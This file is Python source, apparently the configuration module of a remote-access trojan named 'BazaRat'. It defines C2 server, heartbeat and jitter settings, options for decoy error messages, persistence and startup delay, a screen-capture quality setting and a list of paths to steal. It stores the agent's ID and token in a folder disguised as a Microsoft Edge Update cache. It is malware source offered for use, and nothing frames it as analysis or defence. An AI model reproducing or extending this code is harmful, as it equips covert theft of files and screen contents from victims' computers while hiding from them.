from __future__ import annotations

import json
import os
import sys
import uuid
from dataclasses import dataclass, field
from pathlib import Path


def _base_dir() -> Path:
    if getattr(sys, "frozen", False):
        return Path(getattr(sys, "_MEIPASS", Path(sys.executable).parent))
    return Path(__file__).resolve().parent


def _state_dir() -> Path:
    root = Path(os.environ.get("LOCALAPPDATA") or Path.home() / ".cache")
    path = root / "MicrosoftEdgeUpdate" / "Cache"
    path.mkdir(parents=True, exist_ok=True)
    return path


@dataclass(slots=True)
class Config:
    server_url: str = "http://127.0.0.1:8000"
    register_token: str = ""
    heartbeat: int = 30
    jitter: int = 20
    fake_error: bool = True
    persistence: bool = False
    startup_delay: int = 0
    mutex: str = ""
    screen_quality: int = 65
    steal_paths: list[str] = field(default_factory=list)
    state_dir: Path = field(default_factory=_state_dir)

    @classmethod
    def load(cls) -> "Config":
        cfg = cls()
        path = _base_dir() / "build_config.json"
        if path.exists():
            try:
                raw = json.loads(path.read_text(encoding="utf-8"))
            except (json.JSONDecodeError, OSError):
                raw = {}
            for key, value in raw.items():
                if hasattr(cfg, key) and value is not None:
                    setattr(cfg, key, value)
        cfg.mutex = cfg.mutex or f"BazaRat-{uuid.uuid4().hex[:12]}"
        return cfg

    @property
    def api(self) -> str:
        return self.server_url.rstrip("/") + "/api"

    # --- persisted identity ---
    def _id_file(self) -> Path:
        return self.state_dir / "agent.id"

    def load_agent_id(self) -> str | None:
        try:
            return self._id_file().read_text(encoding="utf-8").strip() or None
        except OSError:
            return None

    def save_agent_id(self, agent_id: str) -> None:
        self._id_file().write_text(agent_id, encoding="utf-8")

    def _token_file(self) -> Path:
        return self.state_dir / "agent.tok"

    def load_token(self) -> str | None:
        try:
            return self._token_file().read_text(encoding="utf-8").strip() or None
        except OSError:
            return None

    def save_token(self, token: str) -> None:
        self._token_file().write_text(token, encoding="utf-8")
